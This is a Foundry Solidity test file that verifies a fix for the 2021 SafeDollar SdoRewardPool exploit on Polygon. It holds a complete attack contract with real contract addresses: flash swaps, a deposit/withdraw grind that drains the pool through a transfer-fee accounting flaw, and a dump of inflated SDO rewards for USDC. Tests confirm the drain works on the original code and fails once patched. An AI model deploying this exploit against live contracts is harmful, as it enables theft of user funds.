// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the SafeDollar (Jun 2021) SdoRewardPool exploit.
//
// The fix (patch/fix.diff): SdoRewardPool.deposit() credits user.amount with the
// pool's lpToken balance increase across safeTransferFrom, not with the `_amount`
// argument. PLX keeps 0.1% of every transfer, so the old code credited more PLX than
// the pool received and every deposit->withdraw round trip paid the difference out of
// the pool's own balance (the reward divisor).
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/SdoRewardPool.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs.
//
// Run offline: _shared/run_poc.sh 2021-06-SafeDollar_exp --disable-block-gas-limit -vv
// (the 299-round grind needs ~41M gas; without the flag forge caps the test at Polygon's
// ~20.8M block gas limit and the control tests, including the original testExploit, run out of gas)

interface ISdoRewardPool {
    function deposit(uint256 _pid, uint256 _amount) external;
    function withdraw(uint256 _pid, uint256 _amount) external;
    function userInfo(uint256 _pid, address _user) external view returns (uint256 amount, uint256 rewardDebt);
    function pendingReward(uint256 _pid, address _user) external view returns (uint256);
}

IERC20 constant SDO_ = IERC20(0x86BC05a6f65efdaDa08528Ec66603Aef175D967f);
IERC20 constant WMATIC_ = IERC20(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
IERC20 constant PLX_ = IERC20(0x7A5dc8A09c831251026302C93A778748dd48b4DF);
IERC20 constant USDC_ = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0xe5C67Ba380FB2F70A47b489e94BCeD486bb8fB74);
ISdoRewardPool constant POOL = ISdoRewardPool(0x17684f4d5385FAc79e75CeafC93f22D90066eD5C);
Uni_Pair_V2 constant PAIR1 = Uni_Pair_V2(0xD33992A7367523B04949C7693d6506d4a7e19446); // WETH/PLX_
Uni_Pair_V2 constant PAIR2 = Uni_Pair_V2(0x948d4AE4e9Ebf2AC6E787D29B94d0fF440EF2e4D); // WMATIC_/PLX_
address constant SDO_USDC_PAIR = 0x364A9222b1d9CE64725Cb3FfA32aF3Cf99d5BdE6;

/// `depositToken` from test/SafeDollar_exp.sol (the staking clone that harvests and dumps).
contract StakeClone {
    function depositPLX() external payable {
        address(WMATIC_).call{value: 1 ether}("");
        address[] memory path = new address[](2);
        path[0] = address(WMATIC_);
        path[1] = address(PLX_);
        WMATIC_.approve(address(ROUTER), type(uint256).max);
        PLX_.approve(address(POOL), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WMATIC_.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        POOL.deposit(uint256(9), PLX_.balanceOf(address(this)));
    }

    function withdrawPLX() external {
        POOL.withdraw(uint256(9), PLX_.balanceOf(address(POOL)));
    }

    function sellSDO() external {
        address[] memory path = new address[](2);
        path[0] = address(SDO_);
        path[1] = address(USDC_);
        USDC_.approve(address(ROUTER), type(uint256).max);
        SDO_.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            20_000_000_000_000 * 1e18, 0, path, address(this), block.timestamp
        );
    }
}

/// The DeFiHackLabs attack from test/SafeDollar_exp.sol (ContractTest.testExploit +
/// polydexCall), moved into its own contract so it can run against both versions.
/// The test drives the two vm.warp() calls between the phases.
contract SafeDollarAttacker {
    StakeClone public clone;
    uint256 amounts0;
    uint256 amounts1;

    receive() external payable {}

    /// Phase 1: wrap MATIC, seed a ~216 PLX stake from the clone.
    function seed() external payable {
        PLX_.approve(address(POOL), type(uint256).max);
        WMATIC_.approve(address(ROUTER), type(uint256).max);
        address(WMATIC_).call{value: 10_000 ether}("");
        clone = new StakeClone{salt: bytes32(uint256(1))}();
        clone.depositPLX{value: 1 ether}();
    }

    /// Phase 2: flash-swap PLX from both pairs and grind the pool's PLX balance.
    function grind() external {
        amounts0 = PLX_.balanceOf(address(PAIR1)) - 1 * 1e18;
        PAIR1.swap(amounts0, 0, address(this), new bytes(1));
    }

    /// Phase 3: harvest the (inflated) reward and dump the SDO for USDC.
    function harvestAndSell() external {
        clone.withdrawPLX();
        clone.sellSDO();
    }

    function polydexCall(address, uint256, uint256, bytes calldata) external {
        if (msg.sender == address(PAIR1)) {
            amounts1 = PLX_.balanceOf(address(PAIR2)) - 1e18;
            PAIR2.swap(0, amounts1, address(this), new bytes(1));
            uint256 amountPLX0 = PLX_.balanceOf(address(this));
            uint256 amountBuy = (amounts0 - amountPLX0) * 1011 / 1000 * 1000 / 995;
            buyPLX(amountBuy);
            PLX_.transfer(address(PAIR1), PLX_.balanceOf(address(this)));
        }
        if (msg.sender == address(PAIR2)) {
            while (PLX_.balanceOf(address(POOL)) > 100) {
                uint256 amount = PLX_.balanceOf(address(this));
                if (PLX_.balanceOf(address(this)) * 5 / 1000 > PLX_.balanceOf(address(POOL))) {
                    amount = PLX_.balanceOf(address(POOL)) * 1000 / 5;
                }
                POOL.deposit(uint256(9), amount);
                POOL.withdraw(uint256(9), amount);
            }
            PLX_.transfer(address(PAIR2), amounts1 * 1000 / 995 + 1e18);
        }
    }

    function buyPLX(uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = address(WMATIC_);
        path[1] = address(PLX_);
        ROUTER.swapTokensForExactTokens(amount, WMATIC_.balanceOf(address(this)), path, address(this), block.timestamp);
    }
}

contract SafeDollarPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x17684f4d5385fac79e75ceafc93f22d90066ed5c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 16_225_172);
        vm.label(address(POOL), "SdoRewardPool");
        vm.label(address(PLX_), "PLX");
        vm.label(address(SDO_), "SDO");
    }

    function _applyPatch() internal {
        vm.etch(address(POOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (SafeDollarAttacker a) {
        a = new SafeDollarAttacker{salt: bytes32(uint256(0x5afe))}();
        vm.deal(address(this), 10_001 ether);
        a.seed{value: 10_001 ether}();
    }

    /// Control: on the original code the attack grinds the pool's PLX to ~90 wei,
    /// mints ~2.8e19 SDO (~28 quintillion) and drains the SDO/USDC pair (same attack, same fork block).
    function test_vulnerable_exploitDrainsUsdcPair() public {
        uint256 pairUsdcBefore = USDC_.balanceOf(SDO_USDC_PAIR);
        uint256 sdoSupplyBefore = SDO_.totalSupply();
        SafeDollarAttacker a = _newAttacker();
        vm.warp(block.timestamp + 5 * 60 * 60);
        a.grind();
        uint256 poolPlxAfterGrind = PLX_.balanceOf(address(POOL));
        vm.warp(block.timestamp + 5 * 60 * 60 + 1);
        a.harvestAndSell();
        StakeClone c = a.clone();

        emit log_named_uint("vulnerable: pool PLX after grind (wei)", poolPlxAfterGrind);
        emit log_named_decimal_uint("vulnerable: SDO minted", SDO_.totalSupply() - sdoSupplyBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC_.balanceOf(address(c)), 6);
        assertLe(poolPlxAfterGrind, 100, "pool PLX ground to dust");
        assertGt(USDC_.balanceOf(address(c)), 188_000e6, "SDO/USDC pair drained");
        assertLt(USDC_.balanceOf(SDO_USDC_PAIR), pairUsdcBefore / 100, "pair keeps <1% of its USDC");
    }

    /// The patched pool: the first grind round trip reverts, the pool keeps its PLX,
    /// no SDO is minted and the SDO/USDC pair keeps its USDC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdcBefore = USDC_.balanceOf(SDO_USDC_PAIR);
        SafeDollarAttacker a = _newAttacker();
        StakeClone c = a.clone();
        (uint256 seedStake,) = POOL.userInfo(9, address(c));
        uint256 poolPlxBefore = PLX_.balanceOf(address(POOL));
        uint256 sdoSupplyBefore = SDO_.totalSupply();

        vm.warp(block.timestamp + 5 * 60 * 60);
        vm.expectRevert("withdraw: not good");
        a.grind();
        assertEq(PLX_.balanceOf(address(POOL)), poolPlxBefore, "pool PLX untouched");

        // The harvest step cannot run either: the clone's stake is ~216 PLX, the pool
        // still holds ~207k PLX, so withdraw(9, PLX.balanceOf(pool)) is rejected.
        vm.warp(block.timestamp + 5 * 60 * 60 + 1);
        vm.expectRevert("withdraw: not good");
        a.harvestAndSell();

        emit log_named_decimal_uint("patched: seed stake credited (PLX)", seedStake, 18);
        emit log_named_decimal_uint("patched: pool PLX (unchanged)", PLX_.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("patched: SDO/USDC pair USDC", USDC_.balanceOf(SDO_USDC_PAIR), 6);
        assertEq(SDO_.totalSupply(), sdoSupplyBefore, "no SDO minted");
        assertEq(USDC_.balanceOf(SDO_USDC_PAIR), pairUsdcBefore, "pair keeps its USDC");
        assertEq(USDC_.balanceOf(address(c)), 0, "attacker gets no USDC");
    }

    /// Honest staking still works: the deposit is credited with exactly the PLX the pool
    /// received, the staker earns a normal reward and can withdraw the whole stake, and
    /// the pool ends with the PLX it started with (no deficit from the transfer fee).
    function test_patched_depositCreditsReceivedAndWithdrawWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 100 ether);
        vm.startPrank(alice);
        address(WMATIC_).call{value: 100 ether}("");
        WMATIC_.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WMATIC_);
        path[1] = address(PLX_);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(100 ether, 0, path, alice, block.timestamp);
        uint256 plx = PLX_.balanceOf(alice);
        PLX_.approve(address(POOL), type(uint256).max);

        uint256 poolBefore = PLX_.balanceOf(address(POOL));
        POOL.deposit(9, plx);
        uint256 received = PLX_.balanceOf(address(POOL)) - poolBefore;
        (uint256 staked,) = POOL.userInfo(9, alice);
        assertEq(staked, received, "credited with what the pool received");
        assertLt(staked, plx, "the PLX transfer fee is borne by the depositor");

        vm.warp(block.timestamp + 1 hours);
        uint256 pending = POOL.pendingReward(9, alice);
        POOL.withdraw(9, staked);
        vm.stopPrank();

        (uint256 left,) = POOL.userInfo(9, alice);
        emit log_named_decimal_uint("patched: alice deposited (PLX)", plx, 18);
        emit log_named_decimal_uint("patched: credited (PLX)", staked, 18);
        emit log_named_decimal_uint("patched: alice SDO reward after 1h", SDO_.balanceOf(alice), 18);
        assertEq(left, 0, "stake fully withdrawn");
        assertEq(PLX_.balanceOf(address(POOL)), poolBefore, "pool balance back to where it was");
        assertGt(SDO_.balanceOf(alice), 0, "reward paid");
        assertEq(SDO_.balanceOf(alice), pending, "reward equals pendingReward");
        assertLt(SDO_.balanceOf(alice), 1_000e18, "reward is a normal emission, not an inflated one");
    }
}
